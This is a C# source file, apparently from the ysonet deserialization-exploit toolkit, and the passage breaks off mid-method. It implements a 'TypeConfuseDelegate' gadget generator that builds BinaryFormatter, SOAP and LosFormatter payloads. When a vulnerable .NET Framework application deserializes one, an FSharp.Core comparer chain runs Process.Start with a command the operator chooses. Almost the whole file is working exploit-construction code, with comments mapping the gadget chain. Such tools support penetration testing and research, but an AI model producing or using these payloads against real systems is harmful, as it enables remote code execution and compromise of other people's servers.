using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Remoting;
using System.Runtime.Serialization;
using System.Runtime.Serialization.Formatters.Binary;
using System.Runtime.Serialization.Formatters.Soap;
using System.Text;
using System.Xml;
using Microsoft.FSharp.Collections;
using Microsoft.FSharp.Core;
using ysonet.Helpers;
using ysonet.Helpers.Core;
using SimpleMinifiedObjectLosFormatter =
    ysonet.Helpers.ModifiedVulnerableBinaryFormatters.SimpleMinifiedObjectLosFormatter;

namespace ysonet.Generators
{
    /*
     * This TypeConfuseDelegate profile authors a CLR2-compatible FSharp.Core equality
     * comparer and uses a Dictionary rebuild instead of an ordered-tree comparer:
     *
     *   Dictionary<string,string>.OnDeserialization
     *     -> HashIdentity+FromFunctions@35<string>
     *        hash -> FromConverter@3114<string,int>
     *                -> empty List<string>.IndexOf
     *        eq   -> Adapt@3006<string,string,bool>
     *                -> FromConverter@3114<string,FSharpFunc<string,bool>>
     *                   -> SortedList<string,FSharpFunc<string,bool>>.get_Item
     *                      -> FromConverter@3114<string,bool>
     *                         -> String.IsNullOrEmpty, Process.Start(string,string)
     *
     * ysonet constructs the equivalent graph with its FSharp.Core 4.3.1 reference.
     * The nested writing binder maps only type metadata to the exact 2.3 CLR2 names;
     * operator-controlled strings never enter that mapping. All graph-specific identities,
     * field contracts, delegate shapes, and record order remain visible in this file.
     */
    public sealed class TypeConfuseDelegateFSharpGenerator : GenericGenerator
    {
        internal const string ToolFSharpIdentity =
            "FSharp.Core, Version=4.3.1.0, Culture=neutral, "
            + "PublicKeyToken=b03f5f7f11d50a3a";
        internal const string TargetFSharpIdentity =
            "FSharp.Core, Version=2.3.0.0, Culture=neutral, "
            + "PublicKeyToken=b03f5f7f11d50a3a";
        internal const string TargetDependencyFileName = "FSharp.Core.net20.dll";

        private const string ToolFromFunctions =
            "Microsoft.FSharp.Collections.HashIdentity+FromFunctions@33";
        private const string ToolFromConverter =
            "<StartupCode$FSharp-Core>.$Prim-types+FromConverter@3146";
        private const string ToolAdapt =
            "Microsoft.FSharp.Core.OptimizedClosures+Adapt@3034";
        private const string ToolInvoke =
            "Microsoft.FSharp.Core.OptimizedClosures+Invoke@3028";
        private const string ToolBinaryDynamic =
            "Microsoft.FSharp.Core.Operators+OperatorIntrinsics+BinaryDynamicImpl@5198";
        private const string FSharpFunc2 = "Microsoft.FSharp.Core.FSharpFunc`2";
        private const string OptimizedFSharpFunc3 =
            "Microsoft.FSharp.Core.OptimizedClosures+FSharpFunc`3";
        private const string Mscorlib20 =
            "mscorlib, Version=2.0.0.0, Culture=neutral, "
            + "PublicKeyToken=b77a5c561934e089";
        private const string System20 =
            "System, Version=2.0.0.0, Culture=neutral, "
            + "PublicKeyToken=b77a5c561934e089";
        private const string SystemCore35 =
            "System.Core, Version=3.5.0.0, Culture=neutral, "
            + "PublicKeyToken=b77a5c561934e089";
        private const string DelegateHolder = "System.DelegateSerializationHolder";
        private const string DelegateEntry =
            "System.DelegateSerializationHolder+DelegateEntry";
        private const string MemberInfoHolder =
            "System.Reflection.MemberInfoSerializationHolder";

        private const string TargetFromFunctionsStem =
            "Microsoft.FSharp.Collections.HashIdentity+FromFunctions@35";
        private const string TargetFromConverterStem =
            "<StartupCode$FSharp-Core>.$Prim-types+FromConverter@3114";
        private const string TargetAdaptStem =
            "Microsoft.FSharp.Core.OptimizedClosures+Adapt@3006";
        private const string TargetInvokeStem =
            "Microsoft.FSharp.Core.OptimizedClosures+Invoke@3000";
        private const string TargetBinaryDynamicStem =
            "Microsoft.FSharp.Core.Operators+OperatorIntrinsics+BinaryDynamicImpl@5136";
        private const string OperatorIntrinsics =
            "Microsoft.FSharp.Core.Operators+OperatorIntrinsics";
        private const string SoapAliasBase =
            "Ysonet.TypeConfuseDelegateFSharp.Soap";

        public override GadgetFacetSet Facets()
        {
            return new GadgetFacetSet()
                .WithKinds(PayloadKind.CodeExecution)
                .WithRequirements(GadgetRequirement.ExtraAssembly,
                    GadgetRequirement.NetFramework)
                .WithVersions(RuntimeVersion.Range(
                    RuntimeVersion.NetFx20, RuntimeVersion.NetFx481));
        }

        public override string Finders()
        {
            return "James Forshaw, Soroush Dalili";
        }

        public override string Contributors()
        {
            return "Soroush Dalili";
        }

        public override string AdditionalInfo()
        {
            return "Targets .NET Framework 2.0-4.8.1 and requires "
                + TargetFSharpIdentity + ". BinaryFormatter and LosFormatter work from "
                + ".NET Framework 2.0; the direct SoapFormatter form additionally needs "
                + ".NET Framework 3.5 (System.Core 3.5). Local --test automatically uses "
                + "the isolated CLR2 host and needs no Workflow or PowerShell compatibility "
                + "setting.";
        }

        public override List<string> Labels()
        {
            // Independent: it owns its whole chain and names the comparer type itself.
            // The NetFx35/NetFx40/PowerShell siblings each need a compatibility setting
            // or a narrow framework build; this profile does not.
            return new List<string> { GadgetTags.Independent };
        }

        public override List<string> SupportedFormatters()
        {
            return new List<string>
            {
                Formatters.BinaryFormatter,
                Formatters.SoapFormatter,
                Formatters.LosFormatter,
            };
        }

        protected override IEnumerable<Clr2SelfTestDependency> Clr2SelfTestDependencies()
        {
            yield return new Clr2SelfTestDependency(
                TargetDependencyPath(),
                TargetFSharpIdentity, TargetDependencyFileName);
        }

        public override object Generate(string formatter, InputArgs inputArgs)
        {
            if (inputArgs == null)
                throw new ArgumentNullException("inputArgs");
            if (formatter == null)
                throw new ArgumentNullException("formatter");
            if (!IsSupported(formatter))
                throw new NotSupportedException(formatter + " is not supported by "
                    + Name() + ".");

            ValidateTargetDependency();

            InputArgs targetArgs = inputArgs.DeepCopy();
            string commandFromFile = targetArgs.CmdFromFile;
            if (commandFromFile != null)
                targetArgs.Cmd = commandFromFile;
            if (string.IsNullOrEmpty(targetArgs.Cmd))
                throw new ArgumentException(Name() + " requires a non-empty shell command.");
            targetArgs.LegacyFx = true;
            if (targetArgs.Test)
                targetArgs.TestClr2 = true;

            string executable = targetArgs.CmdFileName;
            if (string.IsNullOrEmpty(executable))
                throw new ArgumentException(Name() + " requires a non-empty shell command.");
            string arguments = targetArgs.HasArguments ? targetArgs.CmdArguments : "";

            if (IsFormatter(formatter, Formatters.SoapFormatter))
                return SerializeSoap(executable, arguments, targetArgs);

            object graph = BuildGraph(executable, arguments);
            var binder = new FSharp20WritingBinder();
            byte[] binary = SerializeBinary(graph, targetArgs.Minify, binder);
            binder.AssertComplete();

            // BinaryFormatter does not call BindToName for the assembly record of a generic
            // field's array element type. The values array uses a generation-only FSharpFunc
            // subclass, so rewrite exactly that one BinaryLibrary record after a full NRBF
            // walk. The helper cannot touch class names or string values, and the exact-one
            // assertion prevents an incomplete or over-broad mapping.
            int proxyLibraries;
            binary = LegacyFrameworkIdentities.RewriteBinaryFormatterLibraryIdentity(
                binary, typeof(StringBoolFunction).Assembly.FullName,
                TargetFSharpIdentity, out proxyLibraries);
            if (proxyLibraries != 1)
                throw new SerializationException("Expected one proxy array assembly record, "
                    + "found " + proxyLibraries + ".");

            // The minifying writer validates a shortened assembly name against the
            // authoring AppDomain and would otherwise reduce this strong-named dependency
            // to just "FSharp.Core". Keep the dependency bind exact: the isolated CLR2
            // resolver intentionally rejects partial-name requests.
            if (targetArgs.Minify)
            {
                int shortenedLibraries;
                binary = LegacyFrameworkIdentities.RewriteBinaryFormatterLibraryIdentity(
                    binary, "FSharp.Core", TargetFSharpIdentity,
                    out shortenedLibraries);
                if (shortenedLibraries == 0)
                    throw new SerializationException("The minified payload did not contain "
                        + "the expected FSharp.Core library record.");
            }

            byte[] payload = binary;
            if (IsFormatter(formatter, Formatters.LosFormatter))
                payload = SimpleMinifiedObjectLosFormatter
                    .BFStreamToLosFormatterStream(binary);

            // Binary minification and the Los wrapper were already selected above. The
            // common boundary still applies CLR2 framework identities and tests the exact
            // bytes returned to the operator.
            return FinishHandWrittenPayload(payload, formatter, targetArgs, null, true);
        }

        // SoapFormatter cannot author the closed-generic arrays used by Dictionary and the
        // generic SortedList in the BF/Los graph. The direct SOAP form therefore keeps the
        // same FSharp equality comparer and necessary lookup delegate confusion, but uses only
        // string[]/object[] wire arrays:
        //
        //   HashSet<string>.OnDeserialization
        //     -> HashIdentity+FromFunctions@35<string>
        //        hash -> FromConverter@3114<string,int> -> empty List<string>.IndexOf
        //        eq   -> Adapt@3006<string,string,bool>
        //                -> FromConverter@3114<string,FSharpFunc<string,bool>>
        //                   -> [UnaryDynamicImpl, SortedList.get_Item] return-type TCD
        //                      -> Invoke@3000<string,bool,string>
        //                         -> BinaryDynamicImpl@5136<string,string,bool>
        //                            -> Process.Start(executable, arguments)
        //
        // Every closed generic record is authored through a readable non-generic alias and
        // rewritten structurally as an XML QName. No binder, bridge formatter, or hidden
        // payload builder is involved.
        private object SerializeSoap(string executable, string arguments,
            InputArgs inputArgs)
        {
            ValidateSoapTargetShape();

            var binary = new SoapBinaryDynamicProxy();
            var inner = new SoapInvokeProxy(binary, executable);
            var sorted = new SoapSortedLookupProxy(executable, inner);
            var lookup = new SoapLookupFunctionProxy(sorted);
            var adapt = new SoapAdaptProxy(lookup);
            var hash = new SoapHashFunctionProxy(new SoapListProxy());
            var comparer = new SoapFromFunctionsProxy(hash, adapt);
            var root = new SoapHashSetProxy(comparer, executable, arguments);

            string payload;
            using (var stream = new MemoryStream())
            {
                new SoapFormatter().Serialize(stream, root);
                payload = Encoding.UTF8.GetString(stream.ToArray());
            }

            var document = new XmlDocument();
            document.PreserveWhitespace = true;
            document.LoadXml(payload);
            List<string> leafValues = CaptureSoapLeafValues(document);

            XmlElement rootElement = RewriteSoapAlias(document, "Root",
                HashSetStringWireType(), SystemCore35);
            RewriteSoapAlias(document, "Comparer", FromFunctionsWireType(),
                TargetFSharpIdentity);
            RewriteSoapAlias(document, "Adapt", AdaptWireType(),
                TargetFSharpIdentity);
            RewriteSoapAlias(document, "Lookup",
                FromConverterWireType(FSharpStringBoolType() + ", "
                    + TargetFSharpIdentity), TargetFSharpIdentity);
            RewriteSoapAlias(document, "Inner", InvokeWireType(),
                TargetFSharpIdentity);
            RewriteSoapAlias(document, "Binary", BinaryDynamicWireType(),
                TargetFSharpIdentity);
            RewriteSoapAlias(document, "Hash", FromConverterWireType(Int20Type()),
                TargetFSharpIdentity);
            RewriteSoapAlias(document, "List", ListStringType(), Mscorlib20);

            RemoveSoapNamespaceDeclarations(document,
                SoapServices.CodeXmlNamespaceForClrTypeNamespace("",
                    typeof(TypeConfuseDelegateFSharpGenerator).Assembly.FullName));
            RemoveSoapNamespaceDeclarations(document,
                SoapServices.CodeXmlNamespaceForClrTypeNamespace(
                    typeof(TypeConfuseDelegateFSharpGenerator).Namespace,
                    typeof(TypeConfuseDelegateFSharpGenerator).Assembly.FullName));
            AssertSoapLeafValues(document, leafValues);
            AssertNoSoapProxyMetadata(document);
            AssertSoapOperatorText(document, rootElement, executable, arguments);

            payload = document.OuterXml;
            if (inputArgs.Minify)
            {
                payload = XmlMinifier.Minify(payload, null, null,
                    FormatterType.SoapFormatter, true);

                var minified = new XmlDocument();
                minified.PreserveWhitespace = true;
                minified.LoadXml(payload);
                AssertNoSoapProxyMetadata(minified);
                AssertSoapOperatorText(minified,
                    FindSoapElement(minified, HashSetStringWireType(), SystemCore35),
                    executable, arguments);
            }

            return FinishHandWrittenPayload(payload, Formatters.SoapFormatter,
                inputArgs, null, true);
        }

        private static void ValidateSoapTargetShape()
        {
            ValidateDelegateShape();

            Assembly fsharp = typeof(FSharpFunc<,>).Assembly;
            if (!string.Equals(fsharp.FullName, ToolFSharpIdentity,
                StringComparison.Ordinal))
            {
                throw new SerializationException("The tool-side FSharp.Core identity changed: "
                    + fsharp.FullName + ".");
            }
            Type fromFunctions = RequireSoapType(fsharp, ToolFromFunctions)
                .MakeGenericType(typeof(string));
            Type adapt = RequireSoapType(fsharp, ToolAdapt).MakeGenericType(
                typeof(string), typeof(string), typeof(bool));
            Type invoke = RequireSoapType(fsharp, ToolInvoke).MakeGenericType(
                typeof(string), typeof(bool), typeof(string));
            Type binary = RequireSoapType(fsharp, ToolBinaryDynamic).MakeGenericType(
                typeof(string), typeof(string), typeof(bool));

            RequireGeneratedType(fromFunctions, ToolFromFunctions, 1, "hash", "eq");
            RequireClosedGenericArguments(fromFunctions, typeof(string));
            RequireExactBaseType(fromFunctions, typeof(object));
            RequireExactFieldType(fromFunctions, "hash",
                typeof(FSharpFunc<string, int>));
            RequireExactFieldType(fromFunctions, "eq",
                CurrentOptimizedFSharpFunc3Type(
                    typeof(string), typeof(string), typeof(bool)));
            RequireGeneratedType(adapt, ToolAdapt, 3, "f");
            RequireClosedGenericArguments(adapt,
                typeof(string), typeof(string), typeof(bool));
            RequireExactBaseType(adapt, CurrentOptimizedFSharpFunc3Type(
                typeof(string), typeof(string), typeof(bool)));
            RequireExactFieldType(adapt, "f",
                typeof(FSharpFunc<string, FSharpFunc<string, bool>>));
            RequireGeneratedType(invoke, ToolInvoke, 3, "f", "t");
            RequireClosedGenericArguments(invoke,
                typeof(string), typeof(bool), typeof(string));
            RequireExactBaseType(invoke, typeof(FSharpFunc<string, bool>));
            RequireGeneratedType(binary, ToolBinaryDynamic, 3, "minfo");
            RequireClosedGenericArguments(binary,
                typeof(string), typeof(string), typeof(bool));
            RequireExactBaseType(binary, CurrentOptimizedFSharpFunc3Type(
                typeof(string), typeof(string), typeof(bool)));
            RequireExactFieldType(invoke, "f", CurrentOptimizedFSharpFunc3Type(
                typeof(string), typeof(string), typeof(bool)));
            RequireExactFieldType(invoke, "t", typeof(string));
            RequireExactFieldType(binary, "minfo", typeof(MethodInfo));

            Type intrinsics = RequireSoapType(fsharp, OperatorIntrinsics);
            MethodInfo unary = null;
            foreach (MethodInfo method in intrinsics.GetMethods(BindingFlags.Static
                | BindingFlags.Public | BindingFlags.NonPublic))
            {
                if (!string.Equals(method.Name, "UnaryDynamicImpl",
                        StringComparison.Ordinal)
                    || !method.IsGenericMethodDefinition
                    || method.GetGenericArguments().Length != 2)
                    continue;
                ParameterInfo[] parameters = method.GetParameters();
                if (parameters.Length == 1 && parameters[0].ParameterType == typeof(string))
                {
                    unary = method;
                    break;
                }
            }
            if (unary == null)
                throw new SerializationException("The tool-side FSharp UnaryDynamicImpl<T,"
                    + "TResult>(string) method is unavailable.");
            MethodInfo closedUnary = unary.MakeGenericMethod(
                typeof(string), typeof(bool));
            ParameterInfo[] closedUnaryParameters = closedUnary.GetParameters();
            if (closedUnary.ReturnType != typeof(FSharpFunc<string, bool>)
                || closedUnaryParameters.Length != 1
                || closedUnaryParameters[0].ParameterType != typeof(string))
            {
                throw new SerializationException("The tool-side closed "
                    + "UnaryDynamicImpl<string,bool> method shape changed.");
            }

            PropertyInfo sortedItem = typeof(SortedList).GetProperty("Item");
            MethodInfo sortedGetter = sortedItem == null
                ? null : sortedItem.GetGetMethod();
            ParameterInfo[] sortedParameters = sortedGetter == null
                ? new ParameterInfo[0] : sortedGetter.GetParameters();
            if (sortedGetter == null || sortedGetter.IsStatic
                || sortedGetter.ReturnType != typeof(object)
                || sortedParameters.Length != 1
                || sortedParameters[0].ParameterType != typeof(object))
            {
                throw new SerializationException("The current non-generic "
                    + "SortedList.get_Item(object) method shape changed.");
            }

            Type hashSet = typeof(HashSet<string>);
            if (!hashSet.IsSerializable
                || !typeof(ISerializable).IsAssignableFrom(hashSet)
                || !typeof(IDeserializationCallback).IsAssignableFrom(hashSet))
            {
                throw new SerializationException("The current HashSet<string> no longer "
                    + "exposes the serialization callback contract used to author SOAP.");
            }

            RequireSoapField(typeof(List<string>), "_items", typeof(string[]));
            RequireSoapField(typeof(List<string>), "_size", typeof(int));
            RequireSoapField(typeof(List<string>), "_version", typeof(int));
            RequireSoapField(typeof(SortedList), "keys", typeof(object[]));
            RequireSoapField(typeof(SortedList), "values", typeof(object[]));
            RequireSoapField(typeof(SortedList), "_size", typeof(int));
            RequireSoapField(typeof(SortedList), "version", typeof(int));
            RequireSoapField(typeof(SortedList), "comparer", typeof(IComparer));
            RequireSoapField(typeof(SortedList), "keyList", null);
            RequireSoapField(typeof(SortedList), "valueList", null);
        }

        private static Type RequireSoapType(Assembly assembly, string fullName)
        {
            Type type = assembly.GetType(fullName, false);
            if (type == null)
                throw new SerializationException("Required SOAP authoring type is "
                    + "unavailable: " + fullName + " in " + assembly.FullName + ".");
            return type;
        }

        private static void RequireSoapField(Type type, string name, Type expectedType)
        {
            FieldInfo field = type.GetField(name, BindingFlags.Instance
                | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.DeclaredOnly);
            if (field == null || (expectedType != null && field.FieldType != expectedType))
            {
                throw new SerializationException("Required SOAP authoring field changed: "
                    + type.FullName + "." + name + ".");
            }
        }

        // The packaged CLR2 target assembly, as it is really SHIPPED.
        //
        // ysonet.csproj stages the net20 asset from the existing FSharp.Core package
        // under dlls\clr2-deps\ in the output. AssemblyResolver reads that path, so
        // this method asks the shared resolver instead of composing a path of its own.
        //
        // It is deliberately NOT Clr2SelfTestDependency.DirectoryName. That constant names
        // the STAGING directory the child host reads beside itself, which the staging code
        // creates per run; reusing it here silently claimed a distribution path one level
        // above the one the build writes, and nothing staged that path at all. The two
        // folders happening to share a name is a coincidence, not a contract.
        //
        // checkExists is false because ValidateTargetDependency below owns the diagnosis:
        // it distinguishes missing from present-but-wrong-identity, and the resolver's own
        // exception could only say "missing".
        internal const string TargetDependencyDirectoryName = "clr2-deps";

        internal static string TargetDependencyPath()
        {
            return AssemblyResolver.GetDllFullPath(
                TargetDependencyDirectoryName + "/" + TargetDependencyFileName, false);
        }

        private void ValidateTargetDependency()
        {
            string path = TargetDependencyPath();
            if (!File.Exists(path))
                throw new FileNotFoundException("The packaged CLR2 FSharp.Core dependency "
                    + "is missing.", path);

            string actual;
            try { actual = AssemblyName.GetAssemblyName(path).FullName; }
            catch (Exception ex)
            {
                throw new SerializationException("The packaged CLR2 FSharp.Core dependency "
                    + "is not a readable managed assembly.", ex);
            }
            if (!string.Equals(actual, TargetFSharpIdentity, StringComparison.Ordinal))
                throw new SerializationException("The packaged CLR2 FSharp.Core identity "
                    + "changed: expected " + TargetFSharpIdentity + ", found " + actual + ".");
        }

        private static object BuildGraph(string executable, string arguments)
        {
            ValidateDelegateShape();

            StringBoolFunction inner = new StringBoolFunction(executable);
            var lookup = new SortedLookup(executable, arguments, inner);

            FSharpFunc<string, FSharpFunc<string, bool>> equality =
                new LookupFunction(lookup);

            FSharpFunc<string, int> hash = new HashFunction();
            IEqualityComparer<string> comparer =
                HashIdentity.FromFunctions<string>(hash, equality);

            ValidateGraphShape(hash, inner, equality, comparer);
            return new DictionaryMarshal(comparer, executable, arguments);
        }

        private static void ValidateDelegateShape()
        {
            MethodInfo processStart = typeof(Process).GetMethod("Start",
                BindingFlags.Public | BindingFlags.Static, null,
                new Type[] { typeof(string), typeof(string) }, null);
            MethodInfo stringCheck = typeof(string).GetMethod("IsNullOrEmpty",
                BindingFlags.Public | BindingFlags.Static, null,
                new Type[] { typeof(string) }, null);
            MethodInfo listIndex = typeof(List<string>).GetMethod("IndexOf",
                new Type[] { typeof(string) });
            MethodInfo sortedLookup = typeof(SortedList<string, FSharpFunc<string, bool>>)
                .GetProperty("Item").GetGetMethod();
            if (processStart == null || processStart.ReturnType != typeof(Process)
                || stringCheck == null || stringCheck.ReturnType != typeof(bool)
                || listIndex == null || listIndex.ReturnType != typeof(int)
                || sortedLookup == null
                || sortedLookup.ReturnType != typeof(FSharpFunc<string, bool>))
            {
                throw new SerializationException(
                    "A required CLR2 delegate method shape is unavailable.");
            }

            Type holder = typeof(object).Assembly.GetType(DelegateHolder, false);
            Type entry = typeof(object).Assembly.GetType(DelegateEntry, false);
            Type member = typeof(object).Assembly.GetType(MemberInfoHolder, false);
            if (holder == null || entry == null || member == null)
                throw new SerializationException(
                    "A framework serialization holder is unavailable.");
            foreach (string field in new string[] { "type", "assembly", "target",
                "targetTypeAssembly", "targetTypeName", "methodName", "delegateEntry" })
            {
                if (entry.GetField(field, BindingFlags.Instance | BindingFlags.Public
                    | BindingFlags.NonPublic) == null)
                    throw new SerializationException(DelegateEntry
                        + " is missing field " + field + ".");
            }
        }

        private static void ValidateGraphShape(FSharpFunc<string, int> hash,
            FSharpFunc<string, bool> inner,
            FSharpFunc<string, FSharpFunc<string, bool>> equality,
            IEqualityComparer<string> comparer)
        {
            if (!string.Equals(typeof(FSharpFunc<,>).Assembly.FullName,
                ToolFSharpIdentity, StringComparison.Ordinal))
            {
                throw new SerializationException("The tool-side FSharp.Core identity changed: "
                    + typeof(FSharpFunc<,>).Assembly.FullName + ".");
            }

            RequireFromConverterType(CurrentFromConverterType(typeof(string), typeof(int)),
                typeof(string), typeof(int));
            RequireFromConverterType(CurrentFromConverterType(typeof(string), typeof(bool)),
                typeof(string), typeof(bool));
            RequireFromConverterType(CurrentFromConverterType(typeof(string),
                typeof(FSharpFunc<string, bool>)), typeof(string),
                typeof(FSharpFunc<string, bool>));

            Type comparerType = comparer.GetType();
            RequireGeneratedType(comparerType, ToolFromFunctions, 1, "hash", "eq");
            RequireClosedGenericArguments(comparerType, typeof(string));
            RequireExactFieldType(comparerType, "hash", typeof(FSharpFunc<string, int>));
            RequireExactFieldType(comparerType, "eq", CurrentOptimizedFSharpFunc3Type(
                typeof(string), typeof(string), typeof(bool)));

            FieldInfo eq = comparerType.GetField("eq",
                BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic);
            object optimized = eq == null ? null : eq.GetValue(comparer);
            if (optimized == null)
                throw new SerializationException("The FSharp comparer has no populated eq field.");
            Type adaptType = optimized.GetType();
            RequireGeneratedType(adaptType, ToolAdapt, 3, "f");
            RequireClosedGenericArguments(adaptType,
                typeof(string), typeof(string), typeof(bool));
            RequireExactFieldType(adaptType, "f",
                typeof(FSharpFunc<string, FSharpFunc<string, bool>>));

            if (!(hash is HashFunction) || !(inner is StringBoolFunction)
                || !(equality is LookupFunction))
                throw new SerializationException(
                    "The generation proxies no longer match the intended FSharp fields.");
        }

        private static Type CurrentFromConverterType(Type argument, Type result)
        {
            Type open = typeof(FSharpFunc<,>).Assembly.GetType(ToolFromConverter, false);
            if (open == null || !open.IsGenericTypeDefinition
                || open.GetGenericArguments().Length != 2)
                throw new SerializationException("The tool-side " + ToolFromConverter
                    + " definition is unavailable or no longer has generic arity 2.");
            return open.MakeGenericType(argument, result);
        }

        private static Type CurrentOptimizedFSharpFunc3Type(Type first, Type second,
            Type result)
        {
            Type open = typeof(FSharpFunc<,>).Assembly.GetType(OptimizedFSharpFunc3, false);
            if (open == null || !open.IsGenericTypeDefinition
                || open.GetGenericArguments().Length != 3)
            {
                throw new SerializationException("The tool-side " + OptimizedFSharpFunc3
                    + " definition is unavailable or no longer has generic arity 3.");
            }
            return open.MakeGenericType(first, second, result);
        }

        private static void RequireFromConverterType(Type actual, Type argument, Type result)
        {
            RequireGeneratedType(actual, ToolFromConverter, 2, "f");
            RequireClosedGenericArguments(actual, argument, result);
            RequireExactFieldType(actual, "f",
                typeof(Converter<,>).MakeGenericType(argument, result));
        }

        private static void RequireGeneratedType(Type actual, string expectedDefinition,
            int expectedArity, params string[] expectedFields)
        {
            if (actual == null || !actual.IsGenericType)
                throw new SerializationException("Expected constructed tool-side FSharp type "
                    + expectedDefinition + ".");

            Type definition = actual.GetGenericTypeDefinition();
            if (!string.Equals(definition.FullName, expectedDefinition,
                StringComparison.Ordinal))
            {
                throw new SerializationException("Unexpected tool-side FSharp type: expected "
                    + expectedDefinition + ", found " + definition.FullName + ".");
            }
            if (!actual.IsSerializable)
                throw new SerializationException(actual.FullName + " is no longer serializable.");
            if (!definition.IsGenericTypeDefinition
                || definition.GetGenericArguments().Length != expectedArity)
            {
                throw new SerializationException(definition.FullName
                    + " no longer has generic arity " + expectedArity + ".");
            }

            FieldInfo[] fields = definition.GetFields(BindingFlags.Instance
                | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.DeclaredOnly);
            if (fields.Length != expectedFields.Length)
                throw new SerializationException(definition.FullName
                    + " no longer has the expected field count.");
            for (int i = 0; i < expectedFields.Length; i++)
            {
                bool found = false;
                for (int j = 0; j < fields.Length; j++)
                    if (string.Equals(fields[j].Name, expectedFields[i],
                        StringComparison.Ordinal)) { found = true; break; }
                if (!found)
                    throw new SerializationException(definition.FullName
                        + " is missing field " + expectedFields[i] + ".");
            }
        }

        private static void RequireClosedGenericArguments(Type actual,
            params Type[] expectedArguments)
        {
            Type[] arguments = actual.GetGenericArguments();
            if (arguments.Length != expectedArguments.Length)
                throw new SerializationException(actual.FullName
                    + " has an unexpected closed generic arity.");
            for (int i = 0; i < arguments.Length; i++)
            {
                if (arguments[i] != expectedArguments[i])
                {
                    throw new SerializationException(actual.FullName
                        + " has unexpected generic argument " + i + ": expected "
                        + expectedArguments[i].FullName + ", found "
                        + arguments[i].FullName + ".");
                }
            }
        }

        private static void RequireExactFieldType(Type actual, string fieldName,
            Type expectedType)
        {
            FieldInfo field = actual.GetField(fieldName, BindingFlags.Instance
                | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.DeclaredOnly);
            if (field == null || field.FieldType != expectedType)
            {
                throw new SerializationException(actual.FullName + "." + fieldName
                    + " no longer has field type " + expectedType.FullName + "; found "
                    + (field == null ? "(missing)" : field.FieldType.FullName) + ".");
            }
        }

        private static void RequireExactBaseType(Type actual, Type expectedType)
        {
            if (actual.BaseType != expectedType)
            {
                throw new SerializationException(actual.FullName
                    + " no longer has base type " + expectedType.FullName + "; found "
                    + (actual.BaseType == null ? "(missing)" : actual.BaseType.FullName)
                    + ".");
            }
        }

        private static byte[] SerializeBinary(object graph, bool minify,
            SerializationBinder binder)
        {
            using (var stream = new MemoryStream())
            {
                if (minify)
                {
                    var formatter =
                        new ysonet.Helpers.ModifiedVulnerableBinaryFormatters.BinaryFormatter();
                    formatter.Binder = binder;
                    formatter.Serialize(stream, graph);
                }
                else
                {
                    var formatter = new BinaryFormatter();
                    formatter.Binder = binder;
                    formatter.Serialize(stream, graph);
                }
                return stream.ToArray();
            }
        }

        private static string String20Type()
        {
            return "System.String, " + Mscorlib20;
        }

        private static string Bool20Type()
        {
            return "System.Boolean, " + Mscorlib20;
        }

        private static string Int20Type()
        {
            return "System.Int32, " + Mscorlib20;
        }

        private static string Process20Type()
        {
            return "System.Diagnostics.Process, " + System20;
        }

        private static string FromFunctionsWireType()
        {
            return TargetFromFunctionsStem + "[[" + String20Type() + "]]";
        }

        private static string FromConverterWireType(
            string resultAssemblyQualifiedType)
        {
            return TargetFromConverterStem + "[[" + String20Type() + "],["
                + resultAssemblyQualifiedType + "]]";
        }

        private static string AdaptWireType()
        {
            return TargetAdaptStem + "[[" + String20Type() + "],["
                + String20Type() + "],[" + Bool20Type() + "]]";
        }

        private static string InvokeWireType()
        {
            // Target Invoke@3000 generic order is T2, TResult, T1. It carries T1 in
            // field t and presents FSharpFunc<T2,TResult> to the lookup caller.
            return TargetInvokeStem + "[[" + String20Type() + "],["
                + Bool20Type() + "],[" + String20Type() + "]]";
        }

        private static string BinaryDynamicWireType()
        {
            return TargetBinaryDynamicStem + "[[" + String20Type() + "],["
                + String20Type() + "],[" + Bool20Type() + "]]";
        }

        private static string HashSetStringWireType()
        {
            return "System.Collections.Generic.HashSet`1[[" + String20Type() + "]]";
        }

        private static string FSharpStringBoolType()
        {
            return "Microsoft.FSharp.Core.FSharpFunc`2[[" + String20Type()
                + "],[" + Bool20Type() + "]]";
        }

        private static string ConverterType(string resultAssemblyQualifiedType)
        {
            return "System.Converter`2[[" + String20Type() + "],["
                + resultAssemblyQualifiedType + "]]";
        }

        private static string ObjectConverterType()
        {
            string object20 = "System.Object, " + Mscorlib20;
            return "System.Converter`2[[" + object20 + "],[" + object20 + "]]";
        }

        private static string ListStringType()
        {
            return "System.Collections.Generic.List`1[[" + String20Type() + "]]";
        }

        private static string SortedLookupType()
        {
            return "System.Collections.Generic.SortedList`2[[" + String20Type()
                + "],[" + FSharpStringBoolType() + ", " + TargetFSharpIdentity + "]]";
        }

        private static void SetFromConverterWireType(SerializationInfo info,
            string resultAssemblyQualifiedType)
        {
            info.FullTypeName = TargetFromConverterStem + "[[" + String20Type()
                + "],[" + resultAssemblyQualifiedType + "]]";
            info.AssemblyName = TargetFSharpIdentity;
        }

        private static void SetSoapAlias(SerializationInfo info, string alias)
        {
            info.FullTypeName = SoapAliasBase + "." + alias + "." + alias;
            info.AssemblyName = SoapAliasBase + "." + alias;
        }

        private static XmlElement RewriteSoapAlias(XmlDocument document, string alias,
            string targetFullTypeName, string targetAssembly)
        {
            string sourceNamespace = SoapServices.CodeXmlNamespaceForClrTypeNamespace(
                SoapAliasBase + "." + alias, SoapAliasBase + "." + alias);
            string targetNamespace = SoapServices.CodeXmlNamespaceForClrTypeNamespace(
                "", targetAssembly);
            XmlNodeList matches = document.GetElementsByTagName(alias, sourceNamespace);
            if (matches.Count != 1)
            {
                throw new SerializationException("Expected exactly one generation-only "
                    + "SOAP alias " + alias + ", found " + matches.Count + ".");
            }

            XmlElement source = matches[0] as XmlElement;
            if (source == null || source.ParentNode == null)
                throw new SerializationException("SOAP alias " + alias
                    + " has no replaceable element.");

            XmlElement replacement = document.CreateElement(source.Prefix,
                XmlConvert.EncodeLocalName(targetFullTypeName), targetNamespace);
            const string xmlnsNamespace = "http://www.w3.org/2000/xmlns/";
            XmlAttribute declaration = document.CreateAttribute(
                string.IsNullOrEmpty(source.Prefix) ? "" : "xmlns",
                string.IsNullOrEmpty(source.Prefix) ? "xmlns" : source.Prefix,
                xmlnsNamespace);
            declaration.Value = targetNamespace;
            replacement.Attributes.Append(declaration);

            foreach (XmlAttribute attribute in source.Attributes)
            {
                bool ownDeclaration = attribute.NamespaceURI == xmlnsNamespace
